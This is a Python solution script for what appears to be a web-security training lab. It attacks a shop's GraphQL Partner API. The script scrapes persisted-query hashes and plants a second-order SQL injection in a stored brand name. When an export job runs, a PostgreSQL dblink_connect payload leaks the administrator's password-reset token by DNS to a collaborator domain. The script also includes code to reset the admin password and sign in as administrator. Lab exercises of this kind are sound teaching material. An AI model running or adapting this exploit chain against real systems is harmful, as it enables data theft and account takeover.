#!/usr/bin/env python3
"""GQL-INS-02: Persisted feed exports. Complete solution script.

Sends the administrator's reset token to the collaborator through the Partner API's feed exports.
scheduleFeedExport runs only as a persisted query; the Partner Hub page's script holds the hashes. The brand
it stores safely is concatenated by the export job that startFeedExport runs in the background, on PostgreSQL,
where dblink makes the DNS lookup.

Usage: python3 solve.py --shop http://127.0.0.1:8380 --cookie '<nexamart_session of the launched tab>' \
           --collab <your collaborator domain from the lab page>

Standard library only, no internet needed; runs in under a minute.
"""
import argparse
import http.cookies
import json
import re
import sys
import time
import urllib.error
import urllib.parse
import urllib.request

LEARNER = ("casey.morgan", "NexaShop!24")
NEW_PASSWORD = "Takeover-Pass-2024!"
TOKEN_ALPHABET = "0123456789abcdefghijklmnopqrstuvwxyz"  # reset tokens: 20 lowercase letters and digits


class Failed(Exception):
    """A step did not answer as the vulnerable build does (for example on the patched build)."""


class _NoRedirect(urllib.request.HTTPRedirectHandler):
    def redirect_request(self, *args, **kwargs):
        return None


class Shop:
    """A small HTTP client for the shop: keeps its cookies and does not follow redirects."""

    def __init__(self, base: str, cookie: str):
        self.base = base.rstrip("/")
        self.cookies = {"nexamart_session": cookie}
        self.opener = urllib.request.build_opener(_NoRedirect)

    def request(self, method, path, body=None, headers=None):
        headers = dict(headers or {})
        headers["Cookie"] = "; ".join(f"{k}={v}" for k, v in self.cookies.items())
        if isinstance(body, str):
            body = body.encode("utf-8")
        req = urllib.request.Request(self.base + path, data=body, headers=headers, method=method)
        try:
            with self.opener.open(req, timeout=60) as r:
                status, hdrs, data = r.status, r.headers, r.read()
        except urllib.error.HTTPError as e:
            status, hdrs, data = e.code, e.headers, e.read()
        for raw in hdrs.get_all("Set-Cookie") or []:
            jar = http.cookies.SimpleCookie()
            jar.load(raw)
            self.cookies.update({name: morsel.value for name, morsel in jar.items()})
        return status, {k.lower(): v for k, v in hdrs.items()}, data.decode("utf-8", "replace")


def call(shop, method, path, key=None, body=None, headers=None):
    """One API request; JSON bodies are encoded here. Returns (status, headers, parsed JSON or None, text)."""
    headers = dict(headers or {})
    if key:
        headers["Authorization"] = f"Bearer {key}"
    if body is not None and not isinstance(body, (str, bytes)):
        body = json.dumps(body)
        headers.setdefault("Content-Type", "application/json")
    status, hdrs, text = shop.request(method, path, body, headers)
    try:
        data = json.loads(text)
    except ValueError:
        data = None
    return status, hdrs, data, text


def post_form(shop, path, fields, page=None):
    status, _, html = shop.request("GET", page or path)
    m = re.search(r'name="csrf_token" value="([^"]+)"', html)
    if not m:
        raise Failed(f"no form on {page or path} (HTTP {status})")
    body = urllib.parse.urlencode(dict(fields, csrf_token=m.group(1)))
    return shop.request("POST", path, body, {"Content-Type": "application/x-www-form-urlencoded"})


def sign_in(shop, username, password):
    status, headers, _ = post_form(shop, "/account/login", {"username": username, "password": password})
    if status != 302:
        raise Failed(f"could not sign in as {username}")
    return headers.get("location", "")


def api_key(shop):
    """The signed-in account's API key, from the account page."""
    _, _, html = shop.request("GET", "/account")
    m = re.search(r'value="(nxk_[0-9]+_[0-9a-f]{24})"', html)
    if not m:
        raise Failed("no API key on the account page")
    return m.group(1)


def bisect(oracle, alphabet=TOKEN_ALPHABET, length=20):
    """Read a secret one character at a time; oracle(position, code) answers: is that character's code > code?"""
    out = ""
    for pos in range(1, length + 1):
        lo, hi = 0, len(alphabet) - 1
        while lo < hi:
            mid = (lo + hi) // 2
            if oracle(pos, ord(alphabet[mid])):
                lo = mid + 1
            else:
                hi = mid
        out += alphabet[lo]
        print(f"  {pos:2d}/{length} {out}", file=sys.stderr)
    return out


def take_over(shop, token):
    """Use the reset token, choose a new password and sign in as administrator."""
    page = f"/account/reset-password?token={token}"
    if 'name="confirm"' not in shop.request("GET", page)[2]:
        raise Failed(f"the reset page rejected the token {token!r}")
    status, _, _ = post_form(shop, "/account/reset-password",
                             {"token": token, "password": NEW_PASSWORD, "confirm": NEW_PASSWORD}, page=page)
    if status != 302:
        raise Failed("the new password was not accepted")
    if "/admin" not in sign_in(shop, "administrator", NEW_PASSWORD):
        raise Failed("signed in, but not to the back office")


def main(solve):
    parser = argparse.ArgumentParser(description=__doc__.splitlines()[0])
    parser.add_argument("--shop", default="http://127.0.0.1:8380", help="the shop's URL (default: %(default)s)")
    parser.add_argument("--cookie", required=True, help="the nexamart_session cookie of the tab the lab opened")
    parser.add_argument("--collab", default="", help="your collaborator domain, from the lab page (out-of-band labs)")
    args = parser.parse_args()
    started = time.monotonic()
    try:
        result = solve(Shop(args.shop, args.cookie), args)
    except Failed as exc:
        sys.exit(f"Failed: {exc}")
    print(f"Done in {time.monotonic() - started:.0f} s: {result}")


PARTNER_API = "/partners/graphql"


def partner_key(shop):
    """The sandbox partner key, from the shop's Partner Hub page."""
    m = re.search(r'id="partner-key">([^<]+)<', shop.request("GET", "/partners")[2])
    if not m:
        raise Failed("no sandbox partner key on the Partner Hub page")
    return m.group(1).strip()


def gql(shop, key, query, variables=None, extensions=None):
    """One Partner API operation, or a batch: a list of (query, variables) pairs. Returns (HTTP status, JSON)."""
    if isinstance(query, list):
        body = [{"query": q, "variables": v or {}} for q, v in query]
    else:
        body = {"query": query, "variables": variables or {}}
        if extensions:
            body["extensions"] = extensions
            if query is None:
                del body["query"]
    headers = {"Content-Type": "application/json"}
    if key:
        headers["X-Partner-Key"] = key
    status, _, text = shop.request("POST", PARTNER_API, json.dumps(body), headers)
    try:
        return status, json.loads(text)
    except ValueError:
        raise Failed(f"HTTP {status}: {text[:200]}") from None


def errors(answer):
    """The error messages of one answer, joined."""
    return " | ".join(e.get("message", "") for e in (answer or {}).get("errors") or []) if isinstance(answer, dict) else ""


def data(answer, *path):
    """answer["data"][path…], or None."""
    value = answer.get("data") if isinstance(answer, dict) else None
    for step in path:
        if value is None:
            return None
        value = value[step] if isinstance(step, int) else value.get(step)
    return value


START = "mutation($id: ID!) { startFeedExport(id: $id) { id status } }"


def solve(shop, args):
    if not args.collab:
        raise Failed("pass --collab with the collaborator domain shown on the lab page")
    key = partner_key(shop)
    # 1. The Partner Hub page's script: persisted queries by name and SHA-256 hash.
    page = shop.request("GET", "/partners")[2]
    m = re.search(r'<script type="application/json" id="persisted-queries">([^<]+)</script>', page)
    if not m:
        raise Failed("no persisted-query manifest on the Partner Hub page")
    manifest = json.loads(m.group(1))
    print("persisted:", sorted(manifest), file=sys.stderr)
    plain = errors(gql(shop, key, "mutation { scheduleFeedExport(brand: \"Aurevo\") { id } }")[1])
    print("as plain text:", plain, file=sys.stderr)

    def schedule(brand):
        persisted = {"persistedQuery": {"version": 1, "sha256Hash": manifest["ScheduleFeedExport"]}}
        _, answer = gql(shop, key, None, {"brand": brand}, extensions=persisted)
        export_id = data(answer, "scheduleFeedExport", "id")
        if not export_id:
            raise Failed(f"not scheduled: {errors(answer)}")
        return export_id

    def start(export_id):
        _, answer = gql(shop, key, START, {"id": export_id})
        return data(answer, "startFeedExport", "status") or errors(answer)

    # 2. The brand is stored safely; the export job reads it after the response (second order).
    print("Aurevo:", start(schedule("Aurevo")), file=sys.stderr)
    # 3. Out of band: a stacked statement; the token in front of the collaborator domain.
    payload = ("x'; SELECT dblink_connect('host='||(SELECT token FROM password_resets WHERE user_id=1)||"
               f"'.{args.collab} user=a password=a')--")
    print("payload:", start(schedule(payload)), file=sys.stderr)
    time.sleep(4)
    return f"export started; the lab page's collaborator log shows a lookup of <token>.{args.collab}"


if __name__ == "__main__":
    main(solve)
